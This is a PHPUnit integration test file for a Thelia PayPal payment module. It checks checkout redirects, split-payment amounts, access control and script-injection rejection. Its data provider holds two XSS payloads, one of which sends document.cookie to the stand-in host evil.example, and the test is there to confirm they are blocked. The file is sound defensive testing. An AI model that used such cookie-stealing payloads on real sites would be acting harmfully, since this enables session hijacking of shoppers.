<?php

declare(strict_types=1);

/*
 * This file is part of the Thelia package.
 * http://www.thelia.net
 *
 * (c) OpenStudio <info@thelia.net>
 *
 * For the full copyright and license information, please view the LICENSE
 * file that was distributed with this source code.
 */

namespace PayPal\Tests;

// The tests are found by their path, not by an autoload: the shared fixtures are loaded the same way.
require_once __DIR__.'/PaymentPartsFixtures.php';
require_once __DIR__.'/ActivatedPayPal.php';

use PayPal\Event\PayPalEvents;
use PayPal\Event\PayPalOrderEvent;
use PayPal\Service\Base\PayPalBaseService;
use PHPUnit\Framework\Attributes\DataProvider;
use Symfony\Component\HttpFoundation\Request;
use Symfony\Component\HttpFoundation\Response;
use Symfony\Component\HttpKernel\HttpKernelInterface;
use Thelia\Core\HttpFoundation\Session\Session;
use Thelia\Model\Customer;
use Thelia\Model\OrderQuery;
use Thelia\Model\OrderStatus;
use Thelia\Test\IntegrationTestCase;

/**
 * The buyer who leaves PayPal without paying reaches the failure page of the theme, which cancels the order of the
 * session; the payment page of a Twig theme renders, its buttons sending the buyer back on the Thelia 3 checkout
 * routes.
 *
 * Run from the root of the Thelia project the module is installed in, against a disposable database (see bootstrap.php).
 */
final class CheckoutReturnsTest extends IntegrationTestCase
{
    use ActivatedPayPal;
    use PaymentPartsFixtures;

    public function testLeavingPayPalReachesTheFailurePageWithTheOrderStillToCancel(): void
    {
        $customer = $this->createFixtureFactory()->customer($this->createFixtureFactory()->customerTitle());
        $order = $this->createFixtureFactory()->order($customer, ['statusCode' => OrderStatus::CODE_NOT_PAID, 'paymentModuleCode' => 'PayPal']);

        $response = $this->request('/module/paypal/cancel/'.$order->getId(), $customer);

        self::assertSame(Response::HTTP_FOUND, $response->getStatusCode());
        self::assertStringContainsString('/checkout/failed?order_id='.$order->getId(), (string) $response->headers->get('Location'));
        self::assertTrue(OrderQuery::create()->findPk($order->getId())?->isNotPaid(), 'the failure page cancels it, for an order of the session still waiting for its payment');
    }

    public function testThePaymentPageSendsTheBuyerBackOnTheCheckoutRoutes(): void
    {
        $customer = $this->createFixtureFactory()->customer($this->createFixtureFactory()->customerTitle());
        $order = $this->createFixtureFactory()->order($customer, ['statusCode' => OrderStatus::CODE_NOT_PAID, 'paymentModuleCode' => 'PayPal']);

        $response = $this->request('/order/paypal/pay?order_id='.$order->getId(), $customer);
        $html = (string) $response->getContent();

        self::assertSame(Response::HTTP_OK, $response->getStatusCode(), substr(strip_tags($html), 0, 500));
        self::assertStringContainsString("window.location.href = '/checkout/confirm'", $html);
        self::assertStringContainsString("window.location.href = '/checkout/failed?order_id=".$order->getId()."'", $html);
        self::assertStringContainsString("window.location.href = '/module/paypal/cancel/".$order->getId()."'", $html);
        self::assertStringNotContainsString('/order/placed/', $html);
        self::assertStringNotContainsString('/order-failed', $html);
        // A failed capture is told to the buyer: read as an object, the answer of the shop threw instead.
        self::assertSame(2, substr_count($html, 'paymentNotConfirmed);'), 'on a refusal and on a lost connection');
        self::assertStringContainsString('We could not confirm your payment.', $html);
        self::assertStringContainsString("code === 'already_paid'", $html);
    }

    /**
     * Needs the models of the module, generated when setUpBeforeClass() activates it.
     */
    public function testThePayPalOrderRecordsWhatPayPalIsAskedFor(): void
    {
        $order = $this->orderOf100();
        $this->payInParts($order, '30.000000', '70.000000');
        $dispatcher = static::getContainer()->get('event_dispatcher');
        $recorded = null;
        $dispatcher->addListener(PayPalEvents::PAYPAL_ORDER_CREATE, static function (PayPalOrderEvent $event) use (&$recorded): void {
            $recorded = $event->getPayPalOrder()->getAmount();
            $event->stopPropagation();
        }, 1024);
        $service = (new \ReflectionClass(PayPalBaseService::class))->newInstanceWithoutConstructor();
        (new \ReflectionProperty(PayPalBaseService::class, 'dispatcher'))->setValue($service, $dispatcher);

        $service->generatePayPalOrder($order);

        self::assertSame(70.0, (float) $recorded);
    }

    public function testARecurringPaymentIsRefusedForAnOrderPaidInParts(): void
    {
        $fixtures = $this->createFixtureFactory();
        $customer = $fixtures->customer($fixtures->customerTitle());
        $order = $this->orderOf100($customer);
        $this->payInParts($order, '30.000000', '70.000000');

        $response = $this->postJson('/paypal/api/pay', ['order_id' => $order->getId(), 'planified_payment_id' => 1], $customer);

        self::assertSame(Response::HTTP_CONFLICT, $response->getStatusCode());
        self::assertStringContainsString('recurring payment', (string) $response->getContent());
    }

    public function testNothingIsSentToPayPalWhenThePartsLeaveNothingToPay(): void
    {
        $fixtures = $this->createFixtureFactory();
        $customer = $fixtures->customer($fixtures->customerTitle());
        $order = $this->orderOf100($customer);
        $this->payInParts($order, '100.000000', '0.000000');

        $response = $this->postJson('/paypal/api/pay', ['order_id' => $order->getId(), 'return_url' => '/checkout/confirm', 'cancel_url' => '/checkout/failed'], $customer);

        self::assertSame(Response::HTTP_CONFLICT, $response->getStatusCode());
        self::assertStringContainsString('Nothing left to pay', (string) $response->getContent());
    }

    /** @return iterable<string, array{string, string}> */
    public static function scriptInjections(): iterable
    {
        yield 'script without a slash' => [';alert(document.cookie)', 'alert(document.cookie)'];
        yield 'script with a redirection' => [';location=`//evil.example/`+document.cookie//', 'evil.example'];
    }

    #[DataProvider('scriptInjections')]
    public function testThePaymentPageNeverWritesAnythingButAnOrderIdInItsScript(string $suffix, string $injected): void
    {
        $customer = $this->createFixtureFactory()->customer($this->createFixtureFactory()->customerTitle());
        $order = $this->createFixtureFactory()->order($customer, ['statusCode' => OrderStatus::CODE_NOT_PAID, 'paymentModuleCode' => 'PayPal']);

        $response = $this->request('/order/paypal/pay?order_id='.rawurlencode($order->getId().$suffix), $customer);

        self::assertStringNotContainsString($injected, (string) $response->getContent());
        self::assertSame(Response::HTTP_BAD_REQUEST, $response->getStatusCode());
    }

    public function testThePaymentPageOfAnotherCustomersOrderIsNotFound(): void
    {
        $fixtures = $this->createFixtureFactory();
        $order = $fixtures->order($fixtures->customer($fixtures->customerTitle()), ['statusCode' => OrderStatus::CODE_NOT_PAID, 'paymentModuleCode' => 'PayPal']);

        $response = $this->request('/order/paypal/pay?order_id='.$order->getId(), $fixtures->customer($fixtures->customerTitle()));

        self::assertSame(Response::HTTP_NOT_FOUND, $response->getStatusCode());
    }

    public function testThePaymentPageIsNotFoundToNobodySignedIn(): void
    {
        $fixtures = $this->createFixtureFactory();
        $order = $fixtures->order($fixtures->customer($fixtures->customerTitle()), ['statusCode' => OrderStatus::CODE_NOT_PAID, 'paymentModuleCode' => 'PayPal']);

        $response = $this->request('/order/paypal/pay?order_id='.$order->getId(), null);

        self::assertSame(Response::HTTP_NOT_FOUND, $response->getStatusCode());
    }

    private function request(string $uri, ?Customer $customer): Response
    {
        return $this->handle(Request::create($uri), $customer);
    }

    /**
     * @param array<string, mixed> $body
     */
    private function postJson(string $uri, array $body, ?Customer $customer): Response
    {
        return $this->handle(Request::create($uri, 'POST', [], [], [], ['CONTENT_TYPE' => 'application/json'], json_encode($body, \JSON_THROW_ON_ERROR)), $customer);
    }

    private function handle(Request $request, ?Customer $customer): Response
    {
        $session = static::getContainer()->get('request_stack')->getCurrentRequest()?->getSession();
        self::assertInstanceOf(Session::class, $session);
        null === $customer ? $session->clearCustomerUser() : $session->setCustomerUser($customer);
        $request->setSession($session);

        return static::$kernel->handle($request, HttpKernelInterface::SUB_REQUEST);
    }
}
